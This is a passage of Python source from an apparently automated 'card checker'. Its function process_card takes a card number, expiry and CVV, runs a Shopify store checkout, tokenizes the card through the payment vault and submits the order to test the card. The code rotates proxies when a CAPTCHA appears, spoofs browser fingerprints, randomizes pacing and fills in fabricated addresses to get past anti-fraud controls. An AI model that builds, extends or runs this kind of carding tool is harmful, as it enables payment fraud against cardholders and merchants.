            _requires_shipping = info.get('requires_shipping', True)

        async with _session_ctx(proxy_url=proxy, timeout=50, preferred_impersonate=_pref_imp) as session:
            url = ourl
            cart = url + '/cart/add.js'
            checkout = url + '/checkout/'

            cart_headers = {**headers, 'Content-Type': 'application/x-www-form-urlencoded',
                            'Accept': 'application/json, text/javascript'}
            _cart_ok = False
            _cart_status = 0
            try:
                cart_resp = await session.post(cart, data=f'id={variant_id}&quantity=1', headers=cart_headers, **({'proxy': proxy} if proxy else {}))
                _cart_status = cart_resp.status_code
                _cart_ok = _cart_status == 200
            except Exception:
                pass

            if not _cart_ok:
                cart_headers_alt = {**headers, 'Content-Type': 'application/json', 'Accept': 'application/json'}
                try:
                    cr2 = await session.post(cart, json={'items': [{'id': int(variant_id), 'quantity': 1}]},
                                              headers=cart_headers_alt, **({'proxy': proxy} if proxy else {}))
                    _cart_status = cr2.status_code
                    _cart_ok = _cart_status == 200
                except Exception:
                    pass

            if not _cart_ok:
                return False, f"Cart failed with status {_cart_status}", gateway, total_price, currency

            checkout_headers = {
                **headers,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1'
            }
            try:
                response = await session.post(checkout, headers=checkout_headers, **({'proxy': proxy} if proxy else {}))
            except Exception as _ce:
                return False, f"Checkout failed: {str(_ce)[:80]}", gateway, total_price, currency

            checkout_url = str(response.url or '')
            text = response.text or ''

            attempt_token_match = re.search(r'/checkouts/cn/([^/?]+)', checkout_url)
            attempt_token = attempt_token_match.group(1) if attempt_token_match else checkout_url.split('/')[-1].split('?')[0]

            # A1: header case-insensitive
            sst = None
            try:
                if response is not None and response.headers:
                    for _hk, _hv in response.headers.items():
                        if _hk.lower() == 'x-checkout-one-session-token':
                            sst = _hv
                            break
            except Exception:
                pass

            if not sst:
                sst = extract_between(text, 'name="serialized-sessionToken" content="&quot;', '&quot;')
                if not sst:
                    sst = extract_between(text, 'name="serialized-sessionToken" content="', '"')
                if not sst:
                    sst = extract_between(text, '"serializedSessionToken":"', '"')
                if not sst:
                    sst = extract_between(text, 'data-session-token="', '"')
                if not sst:
                    sst = extract_between(text, '"sessionToken":"', '"')

            if 'login' in checkout_url.lower():
                return False, "Site requires login!", gateway, total_price, currency

            queueToken = extract_between(text, 'queueToken&quot;:&quot;', '&quot;') or extract_between(text, '"queueToken":"', '"')
            transformer_fingerprint_v2 = None

            unescaped_text = text.replace('&quot;', '"').replace('&amp;', '&').replace('&#39;', "'")
            stableId = (
                extract_between(text, 'stableId&quot;:&quot;', '&quot;')
                or extract_between(text, '"stableId":"', '"')
                or extract_between(unescaped_text, '"stableId":"', '"')
            )
            if not stableId:
                stableId = _extract_checkout_config_field(unescaped_text, 'stableId')

            if not sst:
                sst = _extract_checkout_config_field(unescaped_text, 'sessionToken')

            merch = (extract_between(text, 'ProductVariantMerchandise/', '&quot;')
                     or extract_between(text, 'ProductVariantMerchandise/', '&q')
                     or extract_between(text, '"merchandiseId":"gid://shopify/ProductVariantMerchandise/', '"'))
            if not merch:
                merch = str(variant_id)

            currency = 'USD'
            if 'currencyCode&quot;:&quot;' in text:
                currency = extract_between(text, 'currencyCode&quot;:&quot;', '&quot;') or 'USD'
            elif '"currencyCode":"' in text:
                currency = extract_between(text, '"currencyCode":"', '"') or 'USD'

            _ccy_key = C2C.get(currency.upper())
            if _ccy_key and _ccy_key in book and _ccy_key != country_code:
                _loc = random.choice(book[_ccy_key]) if isinstance(book[_ccy_key], list) else book[_ccy_key]
                country_code = _loc["countryCode"]
                phone = _loc["phone"]
                street = _loc["address1"]
                city = _loc["city"]
                state = _loc["zoneCode"]
                s_zip = _loc["postalCode"]

            subtotal = (extract_between(text, 'subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;', '&quot;')
                        or extract_between(text, '"subtotalBeforeTaxesAndShipping":{"value":{"amount":"', '"'))
            if not subtotal:
                price_match = re.search(r'"price":\s*"([\d.]+)"', text)
                subtotal = price_match.group(1) if price_match else "0.01"

            build_id = _extract_build_id(response, unescaped_text)

            _qid_token = None
            try:
                # Dynamic QID scraping (falls back to PERSISTED_IDS on any failure)
                try:
                    _qids = await _get_or_scrape_qids(build_id, session, f"{text}\n{unescaped_text}", checkout_url, proxy)
                    if _qids_complete(_qids):
                        _qid_token = _QID_CTX.set(_qids)
                        logger.info(
                            f"[QID] complete 3/3 for build "
                            f"{build_id[:12] if build_id else '?'}"
                        )
                    elif _qids:
                        logger.debug(
                            f"[QID] incomplete {len(_qids)}/3 — using PERSISTED_IDS block"
                        )
                except Exception as _qe:
                    logger.debug(f"[QID] scrape skipped: {_qe}")

                source_token = extract_between(text, 'name="serialized-sourceToken" content="', '"')
                if source_token:
                    source_token = source_token.replace('&quot;', '').strip('"')
                ident_sig = (extract_between(text, 'checkoutCardsinkCallerIdentificationSignature&quot;:&quot;', '&quot;')
                             or extract_between(unescaped_text, 'checkoutCardsinkCallerIdentificationSignature":"', '"'))

                if not sst:
                    return False, "Failed to get session token", gateway, total_price, currency

                headers.update({
                    'shopify-checkout-client': 'checkout-web/1.0',
                    'shopify-checkout-source': f'id="{attempt_token}", type="cn"',
                    'x-checkout-one-session-token': sst,
                    'sec-fetch-dest': 'empty',
                    'sec-fetch-mode': 'cors',
                    'sec-fetch-site': 'same-origin',
                })
                if build_id:
                    headers['x-checkout-web-build-id'] = build_id
                    headers['x-checkout-web-deploy-stage'] = 'production'
                    headers['x-checkout-web-server-handling'] = 'fast'
                    headers['x-checkout-web-server-rendering'] = 'yes'
                if source_token:
                    headers['x-checkout-web-source-id'] = source_token

                if USE_PERSISTED_ENDPOINT and PERSISTED_IDS.get("Proposal"):
                    graphql_url = f'https://{urlparse(ourl).netloc}/checkouts/internal/graphql/persisted'
                else:
                    graphql_url = f'https://{urlparse(ourl).netloc}/checkouts/unstable/graphql'

                _gql_params = {} if USE_PERSISTED_ENDPOINT else {'operationName': 'Proposal'}
                _submit_params = {} if USE_PERSISTED_ENDPOINT else {'operationName': 'SubmitForCompletion'}
                _poll_params = {} if USE_PERSISTED_ENDPOINT else {'operationName': 'PollForReceipt'}

                # --- Proposal #1 (SHIPPING) ---
                ship_json_data = {
                    'query': QUERY_PROPOSAL_SHIPPING,
                    'variables': {
                        'sessionInput': {'sessionToken': sst},
                        'queueToken': queueToken or '',
                        'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                        'delivery': {
                            'deliveryLines': [] if not _requires_shipping else [{
                                'destination': {'partialStreetAddress': {
                                    'address1': street, 'address2': address2, 'city': city,
                                    'countryCode': country_code, 'postalCode': s_zip,
                                    'firstName': firstName, 'lastName': lastName,
                                    'zoneCode': state, 'phone': phone
                                }},
                                'selectedDeliveryStrategy': {
                                    'deliveryStrategyMatchingConditions': {
                                        'estimatedTimeInTransit': {'any': True},
                                        'shipments': {'any': True}
                                    },
                                    'options': {}
                                },
                                'targetMerchandiseLines': {'any': True},
                                'deliveryMethodTypes': ['SHIPPING'],
                                'expectedTotalPrice': {'any': True},
                                'destinationChanged': True
                            }],
                            'noDeliveryRequired': [{'stableId': stableId or '1'}] if not _requires_shipping else [],
                            'useProgressiveRates': False,
                            'prefetchShippingRatesStrategy': None,
                            'supportsSplitShipping': True
                        },
                        'deliveryExpectations': {'deliveryExpectationLines': []},
                        'merchandise': {
                            'merchandiseLines': [{
                                'stableId': stableId or '1',
                                'merchandise': {
                                    'productVariantReference': {
                                        'id': f'gid://shopify/ProductVariantMerchandise/{merch}',
                                        'variantId': f'gid://shopify/ProductVariant/{variant_id}',
                                        'properties': [],
                                        'sellingPlanId': None,
                                        'sellingPlanDigest': None
                                    }
                                },
                                'quantity': {'items': {'value': 1}},
                                'expectedTotalPrice': {'value': {'amount': subtotal, 'currencyCode': currency}},
                                'lineComponentsSource': None,
                                'lineComponents': []
                            }]
                        },
                        'payment': {
                            'totalAmount': {'any': True}, 'paymentLines': [],
                            'billingAddress': {'streetAddress': {
                                'address1': '', 'city': '', 'countryCode': country_code,
                                'lastName': '', 'zoneCode': state, 'phone': ''
                            }}
                        },
                        'buyerIdentity': {
                            'customer': {'presentmentCurrency': currency, 'countryCode': country_code},
                            'email': email, 'emailChanged': False,
                            'phoneCountryCode': country_code,
                            'marketingConsent': [{'email': {'value': email}}],
                            'shopPayOptInPhone': {'countryCode': country_code},
                            'rememberMe': False
                        },
                        'tip': {'tipLines': []},
                        'taxes': {
                            'proposedAllocations': None,
                            'proposedTotalAmount': {'any': True},
                            'proposedTotalIncludedAmount': None,
                            'proposedMixedStateTotalAmount': None,
                            'proposedExemptions': []
                        },
                        'note': {'message': None, 'customAttributes': []},
                        'localizationExtension': {'fields': []},
                        'nonNegotiableTerms': None,
                        'scriptFingerprint': {
                            'signature': None, 'signatureUuid': None,
                            'lineItemScriptChanges': [], 'paymentScriptChanges': [],
                            'shippingScriptChanges': []
                        },
                        'optionalDuties': {'buyerRefusesDuties': False},
                        'transformerFingerprintV2': transformer_fingerprint_v2
                    },
                    'operationName': 'Proposal'
                }

                resp_json = None
                resp_text = ""
                response = None
                for i in range(3):
                    response, resp_text, _ = await make_graphql_request_with_captcha_handling(
                        session, graphql_url, _gql_params, headers, ship_json_data,
                        checkout_url, max_retries=2, proxy=proxy
                    )
                    if resp_text and resp_text.strip() and not resp_text.strip()[:15].lower().startswith(('<', '<!d')):
                        break
                    if i < 2:
                        await asyncio.sleep(3 * (i + 1))

                if not response:
                    return False, f"Proposal #1 request failed: {str(resp_text)[:80]}", gateway, total_price, currency
                _cap_reason_p1 = detect_challenge_reason(resp_text)
                if _cap_reason_p1:
                    logger.warning(f"[CHALLENGE][P1] site={ourl} proxy={proxy} reason={_cap_reason_p1} sample={resp_text[:180]!r}")
                    _cap_cur = _CAPTCHA_RETRY_CTX.get()
                    if _cap_cur < int(_cfg('CAPTCHA_RETRY_MAX', 1)):
                        _alt_pool = [
                            p for p in _proxy_manager._load_fallback()
                            if p and p != proxy and _proxy_manager._score(p) >= 0.2
                        ]
                        if _alt_pool:
                            _next_px = random.choice(_alt_pool[:max(1, len(_alt_pool) // 2)])
                            await _proxy_cb.record_fail(proxy)
                            await _proxy_manager.record_fail(proxy)
                            try:
                                async with _METRICS_LOCK:
                                    _METRICS["CAPTCHA_PROXY_ROTATIONS"] += 1
                            except Exception:
                                pass
                            await asyncio.sleep(random.uniform(0.3, 0.9))
                            _cap_tok = _CAPTCHA_RETRY_CTX.set(_cap_cur + 1)
                            try:
                                return await process_card(
                                    cc, mes, ano, cvv, ourl,
                                    variant_id=variant_id,
                                    proxy_str=_next_px,
                                    _tried_digital=_tried_digital,
                                )
                            finally:
                                try:
                                    _CAPTCHA_RETRY_CTX.reset(_cap_tok)
                                except Exception:
                                    pass
                    return False, "CAPTCHA_REQUIRED", gateway, total_price, currency
                if not resp_text or not resp_text.strip():
                    return False, "Empty response (Proposal #1)", gateway, total_price, currency
                if resp_text.strip().lower().startswith(('<!doctype', '<html', '<?xml')):
                    return False, "Site returned HTML block page", gateway, total_price, currency

                try:
                    resp_json = json.loads(resp_text)
                except json.JSONDecodeError as e:
                    return False, f"Invalid JSON (Proposal #1): {str(e)[:60]}", gateway, total_price, currency

                if 'errors' in resp_json:
                    errs = resp_json.get('errors', [])
                    return False, f"GraphQL Error: {'; '.join(e.get('message', str(e)) for e in errs[:3])}", gateway, total_price, currency

                try:
                    sd = resp_json['data'].get('session')
                    if sd is None:
                        return False, "Session is null", gateway, total_price, currency
                    neg = sd.get('negotiate')
                    if neg is None:
                        return False, "Negotiate null", gateway, total_price, currency
                    result = neg.get('result')
                    if result is None:
                        return False, "Result null", gateway, total_price, currency
                    rt = result.get('__typename', 'Unknown')
                    if rt == 'CheckpointDenied':
                        return False, "Checkpoint Denied", gateway, total_price, currency
                    if rt == 'Throttled':
                        return False, "Throttled", gateway, total_price, currency
                    if rt == 'NegotiationResultFailed':
                        return False, "Negotiation failed", gateway, total_price, currency
                    checkpoint_data = result.get('checkpointData')
                    queueToken = result.get('queueToken') or queueToken
                    sp = result.get('sellerProposal')
                    if sp:
                        transformer_fingerprint_v2 = sp.get('transformerFingerprintV2') or transformer_fingerprint_v2
                        ship_json_data['variables']['transformerFingerprintV2'] = transformer_fingerprint_v2
                    if sp is None:
                        return False, "Seller null", gateway, total_price, currency
                    delivery_data = sp.get('delivery')
                    rt_data = sp.get('runningTotal')
                    if not rt_data:
                        return False, "No runningTotal", gateway, total_price, currency
                    running_total = _safe_get(rt_data, 'value', 'amount', default='0.00')
                except (KeyError, TypeError) as e:
                    return False, f"Parse error: {str(e)[:60]}", gateway, total_price, currency

                if not delivery_data:
                    if not _requires_shipping:
                        delivery_strategy = ''
                        shipping_amount = 0.0
                        delivery_data = {}
                    else:
                        return False, "No delivery data", gateway, total_price, currency

                dt = delivery_data.get('__typename', '')
                if dt == 'PendingTerms':
                    delivery_strategy = ''
                    shipping_amount = 0.0
                elif dt == 'FilledDeliveryTerms':
                    dl = delivery_data.get('deliveryLines', [{}])
                    if dl and dl[0].get('availableDeliveryStrategies'):
                        s0 = dl[0]['availableDeliveryStrategies'][0]
                        delivery_strategy = s0.get('handle', '')
                        try:
                            shipping_amount = float(s0.get('amount', {}).get('value', {}).get('amount', '0'))
                        except Exception:
                            shipping_amount = 0.0
                    else:
                        delivery_strategy = ''
                        shipping_amount = 0.0
                else:
                    delivery_strategy = ''
                    shipping_amount = 0.0

                try:
                    td = sp.get('tax', {})
                    if td and td.get('__typename') == 'FilledTaxTerms':
                        tax_amount = float(td.get('totalTaxAmount', {}).get('value', {}).get('amount', '0'))
                    else:
                        tax_amount = 0.0
                except Exception:
                    tax_amount = 0.0

                pd = sp.get('payment', {})
                if pd and pd.get('__typename') == 'FilledPaymentTerms':
                    for m in pd.get('availablePaymentLines', []):
                        pm = m.get('paymentMethod', {})
                        if pm.get('name') or pm.get('paymentMethodIdentifier'):
                            payment_identifier = pm.get('paymentMethodIdentifier')
                            gateway = pm.get('extensibilityDisplayName') or pm.get('name', 'UNKNOWN')
                            total_price = str(float(running_total) + shipping_amount + tax_amount)
                            break

                if not payment_identifier:
                    return False, "No valid payment method", gateway, total_price, currency

                # --- Proposal #2 (DELIVERY) ---
                del_json_data = {
                    'query': QUERY_PROPOSAL_DELIVERY,
                    'variables': {
                        'sessionInput': {'sessionToken': sst},
                        'queueToken': queueToken or '',
                        'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                        'delivery': {
                            'deliveryLines': [{
                                'selectedDeliveryStrategy': {
                                    'deliveryStrategyMatchingConditions': {
                                        'estimatedTimeInTransit': {'any': True},
                                        'shipments': {'any': True}
                                    },
                                    'options': {}
                                },
                                'targetMerchandiseLines': {'lines': [{'stableId': stableId or '1'}]},
                                'deliveryMethodTypes': ['NONE'],
                                'expectedTotalPrice': {'any': True},
                                'destinationChanged': True
                            }] if not _requires_shipping else [{
                                'destination': {'streetAddress': {
                                    'address1': street, 'address2': address2, 'city': city,
                                    'countryCode': country_code, 'postalCode': s_zip,
                                    'firstName': firstName, 'lastName': lastName,
                                    'zoneCode': state, 'phone': phone
                                }},
                                'selectedDeliveryStrategy': {
                                    'deliveryStrategyByHandle': {
                                        'handle': delivery_strategy or '',
                                        'customDeliveryRate': False
                                    },
                                    'options': {}
                                },
                                'targetMerchandiseLines': {'lines': [{'stableId': stableId or '1'}]},
                                'deliveryMethodTypes': ['SHIPPING'],
                                'expectedTotalPrice': {'value': {'amount': str(shipping_amount), 'currencyCode': currency}},
                                'destinationChanged': False
                            }],
                            'noDeliveryRequired': [],
                            'useProgressiveRates': False,
                            'prefetchShippingRatesStrategy': None,
                            'supportsSplitShipping': True
                        },
                        'deliveryExpectations': {'deliveryExpectationLines': []},
                        'merchandise': ship_json_data['variables']['merchandise'],
                        'payment': {
                            'totalAmount': {'any': True}, 'paymentLines': [],
                            'billingAddress': {'streetAddress': {
                                'address1': street, 'address2': address2, 'city': city,
                                'countryCode': country_code, 'postalCode': s_zip,
                                'firstName': firstName, 'lastName': lastName,
                                'zoneCode': state, 'phone': phone
                            }}
                        },
                        'buyerIdentity': {
                            'customer': {'presentmentCurrency': currency, 'countryCode': country_code},
                            'email': email, 'emailChanged': False,
                            'phoneCountryCode': country_code,
                            'marketingConsent': [{'email': {'value': email}}],
                            'shopPayOptInPhone': {'number': phone, 'countryCode': country_code},
                            'rememberMe': False
                        },
                        'tip': {'tipLines': []},
                        'taxes': {
                            'proposedAllocations': None,
                            'proposedTotalAmount': {'value': {'amount': str(tax_amount), 'currencyCode': currency}},
                            'proposedTotalIncludedAmount': None,
                            'proposedMixedStateTotalAmount': None,
                            'proposedExemptions': []
                        },
                        'note': {'message': None, 'customAttributes': []},
                        'localizationExtension': {'fields': []},
                        'nonNegotiableTerms': None,
                        'scriptFingerprint': {
                            'signature': None, 'signatureUuid': None,
                            'lineItemScriptChanges': [], 'paymentScriptChanges': [],
                            'shippingScriptChanges': []
                        },
                        'optionalDuties': {'buyerRefusesDuties': False},
                        'transformerFingerprintV2': transformer_fingerprint_v2
                    },
                    'operationName': 'Proposal'
                }
                if checkpoint_data:
                    del_json_data['variables']['checkpointData'] = checkpoint_data

                _p_min = float(_cfg("STEP_PACING_MIN_SEC", 0.0) or 0.0)
                _p_max = float(_cfg("STEP_PACING_MAX_SEC", 0.0) or 0.0)
                if _p_max > 0.0 and _p_max >= _p_min:
                    await asyncio.sleep(random.uniform(_p_min, _p_max))

                response, resp_text, _ = await make_graphql_request_with_captcha_handling(
                    session, graphql_url, _gql_params, headers, del_json_data,
                    checkout_url, max_retries=1, proxy=proxy
                )

                _p2_body = resp_text if resp_text else ""

                # --- P4 settlement wait ---
                try:
                    def _p4_on_response(new_text):
                        nonlocal transformer_fingerprint_v2
                        try:
                            _bp = json.loads(new_text)
                            _sp = (((_bp.get("data") or {}).get("session") or {})
                                   .get("negotiate", {}).get("result", {})
                                   .get("sellerProposal") or {})
                            _tfv2 = _sp.get("transformerFingerprintV2")
                            if _tfv2:
                                transformer_fingerprint_v2 = _tfv2
                        except Exception:
                            pass

                    def _p4_factory(qt):
                        try:
                            _p4 = json.loads(json.dumps(del_json_data))
                        except Exception:
                            _p4 = dict(del_json_data)
                            _p4["variables"] = dict(del_json_data.get("variables", {}))
                        _p4["variables"]["queueToken"] = qt or ""
                        if checkpoint_data:
                            _p4["variables"]["checkpointData"] = checkpoint_data
                        if transformer_fingerprint_v2:
                            _p4["variables"]["transformerFingerprintV2"] = transformer_fingerprint_v2
                        return _p4

                    _settled_text = await _wait_for_settled_p4(
                        session, graphql_url, headers, _gql_params,
                        _p4_factory, checkout_url, resp_text,
                        max_polls=8, proxy=proxy,
                        on_response=_p4_on_response,
                    )
                    if _settled_text and _settled_text != resp_text:
                        resp_text = _settled_text
                except Exception as _p4e:
                    logger.debug(f"[P4 wait] skipped: {_p4e}")

                _cap_reason_p2 = detect_challenge_reason(resp_text)
                if _cap_reason_p2:
                    logger.warning(f"[CHALLENGE][P2] site={ourl} proxy={proxy} reason={_cap_reason_p2} sample={resp_text[:180]!r}")
                    _cap_cur2 = _CAPTCHA_RETRY_CTX.get()
                    if _cap_cur2 < int(_cfg('CAPTCHA_RETRY_MAX', 1)):
                        _alt_pool2 = [
                            p for p in _proxy_manager._load_fallback()
                            if p and p != proxy and _proxy_manager._score(p) >= 0.2
                        ]
                        if _alt_pool2:
                            _next_px2 = random.choice(_alt_pool2[:max(1, len(_alt_pool2) // 2)])
                            await _proxy_cb.record_fail(proxy)
                            await _proxy_manager.record_fail(proxy)
                            try:
                                async with _METRICS_LOCK:
                                    _METRICS["CAPTCHA_PROXY_ROTATIONS"] += 1
                            except Exception:
                                pass
                            await asyncio.sleep(random.uniform(0.3, 0.9))
                            _cap_tok2 = _CAPTCHA_RETRY_CTX.set(_cap_cur2 + 1)
                            try:
                                return await process_card(
                                    cc, mes, ano, cvv, ourl,
                                    variant_id=variant_id, proxy_str=_next_px2,
                                    _tried_digital=_tried_digital,
                                )
                            finally:
                                _CAPTCHA_RETRY_CTX.reset(_cap_tok2)
                    return False, "CAPTCHA_REQUIRED on delivery proposal", gateway, total_price, currency

                signed_handles = []
                try:
                    _d2 = json.loads(resp_text) if resp_text else {}
                    _r2 = ((((_d2.get('data') or {}).get('session') or {}).get('negotiate') or {}).get('result') or {})
                    queueToken = _r2.get('queueToken') or queueToken
                    # A3: checkpoint_data from P2
                    _new_ck = _r2.get('checkpointData')
                    if _new_ck:
                        checkpoint_data = _new_ck
                    _sp2 = _r2.get('sellerProposal') or {}
                    transformer_fingerprint_v2 = _sp2.get('transformerFingerprintV2') or transformer_fingerprint_v2

                    _dexp = _sp2.get('deliveryExpectations') or {}
                    _seen_handles = set()
                    for _el in (_dexp.get('deliveryExpectations') or []):
                        if isinstance(_el, dict) and _el.get('signedHandle'):
                            if _el['signedHandle'] not in _seen_handles:
                                signed_handles.append(_el['signedHandle'])
                                _seen_handles.add(_el['signedHandle'])

                    _d_del = _sp2.get('delivery') or {}
                    if _d_del.get('__typename') == 'FilledDeliveryTerms':
                        _d_dl = _d_del.get('deliveryLines') or []
                        if _d_dl:
                            _d_strats = _d_dl[0].get('availableDeliveryStrategies') or []
                            _d_sel = _d_dl[0].get('selectedDeliveryStrategy') or {}
                            if _d_sel.get('handle'):
                                delivery_strategy = _d_sel['handle']
                            elif _d_strats:
                                delivery_strategy = _d_strats[0].get('handle', delivery_strategy)
                            if _d_strats:
                                _d_amt = _d_strats[0].get('amount') or {}
                                try:
                                    shipping_amount = float(_d_amt.get('value', {}).get('amount') or _d_amt.get('amount') or '0')
                                except (ValueError, TypeError):
                                    pass

                    _d_tax = _sp2.get('tax') or {}
                    if _d_tax.get('__typename') == 'FilledTaxTerms':
                        _d_ta = _d_tax.get('totalTaxAmount') or {}
                        try:
                            tax_amount = float(_d_ta.get('value', {}).get('amount') or _d_ta.get('amount') or '0')
                        except (ValueError, TypeError):
                            pass

                    _d_tot = _sp2.get('total') or _sp2.get('runningTotal') or {}
                    _d_tot_amt = _d_tot.get('value', {}).get('amount') or _d_tot.get('amount')
                    if _d_tot_amt:
                        try:
                            running_total = _d_tot_amt
                            total_price = f"{float(_d_tot_amt):.2f}"
                        except (ValueError, TypeError):
                            pass
                except Exception:
                    pass

                _payment_terms_id = (
                    _extract_payment_terms_id(resp_text)
                    or _extract_payment_terms_id(_p2_body)
                )

                # --- A4: Vault tokenization with fallback ---
                payload = {
                    "credit_card": {
                        "number": cc, "month": int(mes), "year": int(ano),
                        "verification_value": cvv,
                        "start_month": None, "start_year": None, "issue_number": "",
                        "name": f"{firstName} {lastName}"
                    },
                    "payment_session_scope": urlparse(url).netloc
                }
                vault_headers = {
                    'Content-Type': 'application/json',
                    'Accept': 'application/json',
                    'Accept-Language': _accept_lang,
                    'Origin': 'https://checkout.pci.shopifyinc.com',
                    'Referer': (
                        f'https://checkout.pci.shopifyinc.com/build/{build_id}/number-ltr.html?identifier=&locationURL='
                        if build_id else 'https://checkout.pci.shopifyinc.com/'
                    ),
                    'User-Agent': _ua,
                    'sec-fetch-dest': 'empty',
                    'sec-fetch-mode': 'cors',
                    'sec-fetch-site': 'same-origin',
                    'sec-fetch-storage-access': 'active',
                }
                if _ch_ua:
                    vault_headers['sec-ch-ua'] = _ch_ua
                    vault_headers['sec-ch-ua-mobile'] = _ch_mobile
                    vault_headers['sec-ch-ua-platform'] = _ch_platform
                if ident_sig:
                    vault_headers['shopify-identification-signature'] = ident_sig
                    vault_headers['x-checkout-cardsink-caller-identification-signature'] = ident_sig

                token = None
                _vault_endpoints = [
                    'https://checkout.pci.shopifyinc.com/sessions',
                    'https://deposit.shopifycs.com/sessions',
                ]
                vresp = None
                _used_fallback = False
                for _idx, _vp in enumerate(_vault_endpoints):
                    try:
                        _vresp = await session.post(_vp, json=payload, headers=vault_headers, **({'proxy': proxy} if proxy else {}))
                        if _vresp.status_code < 500:
                            vresp = _vresp
                            if _idx > 0:
                                _used_fallback = True
                            break
                    except Exception:
                        continue
                if vresp is None:
                    return False, "Vault unreachable", gateway, total_price, currency
                if _used_fallback:
                    try:
                        async with _METRICS_LOCK:
                            _METRICS["PCI_FALLBACK_USED"] += 1
                    except Exception:
                        pass
                try:
                    _vstatus = vresp.status_code
                    _vtext = vresp.text or ""
                    try:
                        token_data = json.loads(_vtext) if _vtext.strip() else {}
                    except Exception:
                        token_data = {}
                    if _vstatus >= 400:
                        _verr = (token_data.get('error') or token_data.get('message')
                                 or token_data.get('errors') or _vtext[:120] or f'VAULT_HTTP_{_vstatus}')
                        if isinstance(_verr, (dict, list)):
                            _verr = json.dumps(_verr)
                        return False, str(_verr)[:120], gateway, total_price, currency
                    token = token_data.get('id')
                except Exception as _ve:
                    return False, f"Vault error: {str(_ve)[:80]}", gateway, total_price, currency

                if not token:
                    return False, 'Unable to get payment token', gateway, total_price, currency

                cc_clean = cc.strip().replace(" ", "").replace("-", "")
                billing_addr = {'streetAddress': {
                    'address1': street, 'address2': address2, 'city': city,
                    'countryCode': country_code, 'postalCode': s_zip,
                    'firstName': firstName, 'lastName': lastName,
                    'zoneCode': state, 'phone': phone
                }}

                if not _requires_shipping:
                    _submit_delivery = {
                        'deliveryLines': [{
                            'selectedDeliveryStrategy': {
                                'deliveryStrategyMatchingConditions': {
                                    'estimatedTimeInTransit': {'any': True},
                                    'shipments': {'any': True}
                                },
                                'options': {'phone': phone}
                            },
                            'targetMerchandiseLines': {'lines': [{'stableId': stableId or '1'}]},
                            'deliveryMethodTypes': ['NONE'],
                            'expectedTotalPrice': {'any': True},
                            'destinationChanged': True
                        }],
                        'noDeliveryRequired': [],
                        'useProgressiveRates': False,
                        'prefetchShippingRatesStrategy': None,
                        'supportsSplitShipping': True
                    }
                else:
                    _submit_delivery = {
                        'deliveryLines': [{
                            'destination': {'streetAddress': {
                                'address1': street, 'address2': address2, 'city': city,
                                'countryCode': country_code, 'postalCode': s_zip,
                                'company': '', 'firstName': firstName, 'lastName': lastName,
                                'zoneCode': state, 'phone': phone, 'oneTimeUse': False
                            }},
                            'selectedDeliveryStrategy': {
                                'deliveryStrategyByHandle': {
                                    'handle': delivery_strategy or '',
                                    'customDeliveryRate': False
                                },
                                'options': {'phone': phone}
                            },
                            'targetMerchandiseLines': {'lines': [{'stableId': stableId or '1'}]},
                            'deliveryMethodTypes': ['SHIPPING', 'LOCAL'],
                            'expectedTotalPrice': {'value': {'amount': str(shipping_amount), 'currencyCode': currency}},
                            'destinationChanged': False
                        }],
                        'noDeliveryRequired': [],
                        'useProgressiveRates': True,
                        'prefetchShippingRatesStrategy': None,
                        'supportsSplitShipping': True
                    }

                submit_variables = {
                    'input': {
                        'sessionInput': {'sessionToken': sst},
                        'queueToken': queueToken or '',
                        'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                        'delivery': _submit_delivery,
                        'merchandise': {
                            'merchandiseLines': [{
                                'stableId': stableId or '1',
                                'merchandise': {
                                    'productVariantReference': {
                                        'id': f'gid://shopify/ProductVariantMerchandise/{merch}',
                                        'variantId': f'gid://shopify/ProductVariant/{variant_id}',
                                        'properties': [],
                                        'sellingPlanId': None,
                                        'sellingPlanDigest': None
                                    }
                                },
                                'quantity': {'items': {'value': 1}},
                                'expectedTotalPrice': {'any': True},
                                'lineComponentsSource': None,
                                'lineComponents': []
                            }]
                        },
                        'memberships': {'memberships': []},
                        'payment': {
                            'totalAmount': {'any': True},
                            'paymentLines': [{
                                'paymentMethod': {
                                    'directPaymentMethod': {
                                        'paymentMethodIdentifier': payment_identifier,
                                        'sessionId': token,
                                        'billingAddress': billing_addr,
                                        'cardSource': None
                                    },
                                    'giftCardPaymentMethod': None,
                                    'ownedGiftCardPaymentMethod': None,
                                    'redeemablePaymentMethod': None,
                                    'walletPaymentMethod': None,
                                    'walletsPlatformPaymentMethod': None,
                                    'localPaymentMethod': None,
                                    'paymentOnDeliveryMethod': None,
                                    'paymentOnDeliveryMethod2': None,
                                    'manualPaymentMethod': None,
                                    'customPaymentMethod': None,
                                    'offsitePaymentMethod': None,
                                    'customOnsitePaymentMethod': None,
                                    'deferredPaymentMethod': None,
                                    'customerCreditCardPaymentMethod': None,
                                    'paypalBillingAgreementPaymentMethod': None,
                                    'remotePaymentInstrument': None
                                },
                                'amount': {'any': True},
                                'dueAt': None
                            }],
                            'billingAddress': billing_addr,
                            'creditCardBin': cc_clean[:8],
                            'allowStoreCredit': False
                        },
                        'buyerIdentity': {
                            'customer': {'presentmentCurrency': currency, 'countryCode': country_code},
                            'email': email, 'emailChanged': False,
                            'phoneCountryCode': country_code,
                            'marketingConsent': [{'email': {'consentState': 'DECLINED', 'value': email}}],
                            'shopPayOptInPhone': {'number': phone, 'countryCode': country_code},
                            'rememberMe': False,
                            'setShippingAddressAsDefault': False
                        },
                        'shopPayArtifact': {'optIn': {
                            'vaultEmail': '', 'vaultPhone': '', 'optInSource': 'REMEMBER_ME'
                        }},
                        'tip': {'tipLines': []},
                        'taxes': {
                            'proposedAllocations': None,
                            'proposedTotalAmount': {'value': {'amount': str(tax_amount), 'currencyCode': currency}},
                            'proposedTotalIncludedAmount': None,
                            'proposedMixedStateTotalAmount': None,
                            'proposedExemptions': []
                        },
                        'note': {'message': None, 'customAttributes': []},
                        'localizationExtension': {'fields': []},
                        'nonNegotiableTerms': None,
                        'scriptFingerprint': {
                            'signature': None, 'signatureUuid': None,
                            'lineItemScriptChanges': [], 'paymentScriptChanges': [],
                            'shippingScriptChanges': []
                        },
                        'optionalDuties': {'buyerRefusesDuties': False},
                        'captcha': None,
                        'cartMetafields': []
                    },
                    'attemptToken': attempt_token,
                    'metafields': [],
